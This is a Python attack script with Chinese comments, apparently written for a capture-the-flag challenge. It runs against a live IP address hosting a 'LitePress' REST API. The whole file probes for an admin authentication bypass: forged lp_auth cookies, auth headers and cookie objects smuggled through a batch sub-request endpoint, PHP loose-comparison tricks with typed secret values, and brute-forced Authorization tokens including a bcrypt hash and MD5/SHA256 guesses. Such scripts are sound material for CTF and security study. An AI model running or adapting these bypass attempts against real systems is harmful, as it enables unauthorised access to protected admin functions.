# -*- coding: utf-8 -*-
"""t97: 复核 lp_auth 对 REST 是否真无效 + 子请求 headers/cookies 通道 + 原生类型 secret"""
import json, hashlib
import requests

BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
S = requests.Session()
ADM = "/lp-json/lp/v2/admin/options"
STA = "/lp-json/lp/v2/admin/stats"

def show(tag, r):
    if r is None:
        print("  %-52s TIMEOUT" % tag); return False
    ok = r.status_code != 403
    mark = "***" if ok else "   "
    if ok or len(r.content) != 76:
        print("  %s %-50s st=%d len=%d %s" % (mark, tag, r.status_code, len(r.content), r.text[:200]))
    return ok

print("=== 0. 复核 lp_auth 对 REST ===")
for h in [{"Cookie": "lp_auth=1"},
          {"Cookie": "lp_auth=1; path=/"},
          {"Cookie": "lp_auth=\"1\""},
          {"Cookie": "lp_auth=1; lp_auth=1"},
          {"Cookie": "LP_AUTH=1"},
          {"Cookie": "lp_auth=1", "Accept": "application/json"},
          {"Cookie": "lp_auth=1", "X-Requested-With": "XMLHttpRequest"}]:
    r = S.get(BASE + ADM, headers={**UA, **h}, timeout=20)
    show("ADM hdr=%s" % h, r)
    r = S.get(BASE + STA, headers={**UA, **h}, timeout=20)
    show("STA hdr=%s" % h, r)

print("\n=== 1. 子请求 headers 通道 ===")
names = ["Cookie", "cookie", "X-LP-Auth", "X-LP-Admin", "X-LP-Token", "Authorization",
         "X-Auth", "Auth", "Credential", "X-Credential", "X-Internal"]
vals = ["lp_auth=1", "1", "true", "admin", "adm_7f59bf",
        "Bearer 1", "Basic YWRtXzdmNTliZjox"]
hit = 0
for p in (ADM, STA):
    for n in names:
        for v in vals:
            body = {"requests": [{"path": p, "headers": {n: v}}]}
            r = S.post(BASE + "/lp-json/lp/v2/batch", json=body, headers=UA, timeout=20)
            try:
                resp = r.json()["responses"][0]
            except Exception:
                print("  ?? bad json", r.text[:150]); continue
            if resp["status"] != 403:
                print("  *** %s headers[%s=%s] -> %s %s" % (p, n, v, resp["status"], json.dumps(resp["body"], ensure_ascii=False)[:250]))
                hit += 1
print("  headers 通道命中:", hit)

print("\n=== 2. 子请求 cookies/auth/credential 对象 ===")
for p in (ADM, STA):
    for key in ("cookies", "cookie", "auth", "credential", "credentials", "session", "user"):
        for v in ({"lp_auth": "1"}, {"lp_auth": 1}, {"admin": True}, "lp_auth=1", 1, True):
            body = {"requests": [{"path": p, key: v}]}
            r = S.post(BASE + "/lp-json/lp/v2/batch", json=body, headers=UA, timeout=20)
            try:
                resp = r.json()["responses"][0]
            except Exception:
                continue
            if resp["status"] != 403:
                print("  *** %s %s=%r -> %s %s" % (p, key, v, resp["status"], json.dumps(resp["body"], ensure_ascii=False)[:250]))
                hit += 1
print("  对象通道命中:", hit)

print("\n=== 3. 原生类型 secret（PHP7 松散比较）===")
for p in (STA, ADM):
    for key in ("secret", "token", "key", "auth", "lp_auth", "pass", "password"):
        for v in (0, False, None, True, 0.0, [], {}, "", "0", 1):
            for container in ("body", "params", "query", "data"):
                body = {"requests": [{"path": p, container: {key: v}}]}
                r = S.post(BASE + "/lp-json/lp/v2/batch", json=body, headers=UA, timeout=20)
                try:
                    resp = r.json()["responses"][0]
                except Exception:
                    continue
                if resp["status"] != 403:
                    print("  *** %s %s{%s:%r} -> %s %s" % (p, container, key, v, resp["status"], json.dumps(resp["body"], ensure_ascii=False)[:300]))
                    hit += 1
print("  原生类型命中:", hit)

print("\n=== 4. Authorization 变体（直连） ===")
h = hashlib
hs = ["$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"]
toks = ["adm_7f59bf", "1", "admin"] + hs + \
       [h.md5(x.encode()).hexdigest() for x in ["adm_7f59bf", "isctf", "litepress", "LitePress"]] + \
       [h.sha256(x.encode()).hexdigest() for x in ["adm_7f59bf", "isctf", "litepress"]]
for t in toks:
    for scheme in ("Bearer", "Basic", "Token", "LP"):
        r = S.get(BASE + ADM, headers={**UA, "Authorization": "%s %s" % (scheme, t)}, timeout=20)
        show("ADM Authorization=%s %s" % (scheme, t[:20]), r)
print("  (无 *** 即全灭)")
